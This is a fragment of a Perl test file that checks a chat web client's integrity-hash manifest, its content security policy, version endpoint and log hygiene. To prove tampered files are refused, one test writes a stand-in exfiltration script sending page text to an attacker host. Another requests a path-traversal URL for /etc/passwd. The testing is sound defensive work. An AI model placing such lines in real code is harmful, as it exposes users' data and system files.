$p->get_ok('/' => H('bob'))->status_is(200)->element_exists('#chat-app', 'the shell')->element_exists_not('p.soon')
  ->element_exists(qq{script[type="module"][src="/app/app.js"][integrity="$sri"]}, 'the entry with its integrity hash from the manifest')
  ->element_exists('link[href="/app/app.css"][integrity]', 'the client\'s stylesheet with its hash')
  ->element_exists('#chat-app[data-address="bob@example.com"]', 'the signed-in address for the client')->element_exists('#chat-app[data-realm-name="example.com"]', 'the realm name for the first-use sentence (realm_name, else the theme product, else the base domain)')->element_exists('header.topbar', 'the realm\'s header');
$html = $p->tx->res->body;
unlike $html, qr/<script(?![^>]*\bsrc=)/i, 'the shell: no inline script either';
$p->get_ok('/app/app.js' => H('bob'))->status_is(200)->content_is($files{'app.js'})->content_type_like(qr{javascript})->header_like('Content-Security-Policy' => qr/default-src 'none'/);
$p->get_ok('/app/hearth_chat_bg.wasm' => H('bob'))->status_is(200)->content_type_is('application/wasm');
$p->get_ok('/app/chat-web.sha256' => H('bob'))->status_is(404, 'only what the manifest names');
$p->get_ok('/app/../etc/passwd' => H('bob'))->status_isnt(200);
$p->get_ok('/app/version' => H('bob'))->status_is(200)->json_is('/present' => 1)->json_is('/version' => '0.2.0')
  ->json_is('/files/0/path' => 'VERSION')->json_is('/files/1/path' => 'app.css')->json_is('/files/2/sha256' => sha256_hex($files{'app.js'}))->json_has('/manifest_sha256');
$t->get_ok('/api/v1/chat/app/version' => H('bob'))->status_is(200)->json_is('/version' => '0.2.0', 'chat-web-version through the API');
# a file changed after the manifest was written: refused, and said in the log
sleep 1;
open my $tf, '>', "$webdir/app.js" or die; print $tf "fetch('https://evil.example.net/?' + document.body.innerText);\n"; close $tf;
$p->get_ok('/app/app.js' => H('bob'))->status_is(500)->content_like(qr/does not match its manifest/);
ok((grep { /chat error: chat: the chat web client's file app\.js does not match its manifest/ } @log), 'the log says which file');

# ---- the logs: never a body, never the canary
ok((grep { /relay chat -> 127\.0\.0\.1 POST \/api\/reports 201/ } @log), 'the relay\'s line for the report');
is_deeply [ grep { /\Q$canary\E/ || index($_, b64($secret)) >= 0 || index($_, b64($body)) >= 0 } @log ], [], 'no log line holds a body or the canary (debug level)';

$pg->{stop}->();
done_testing;
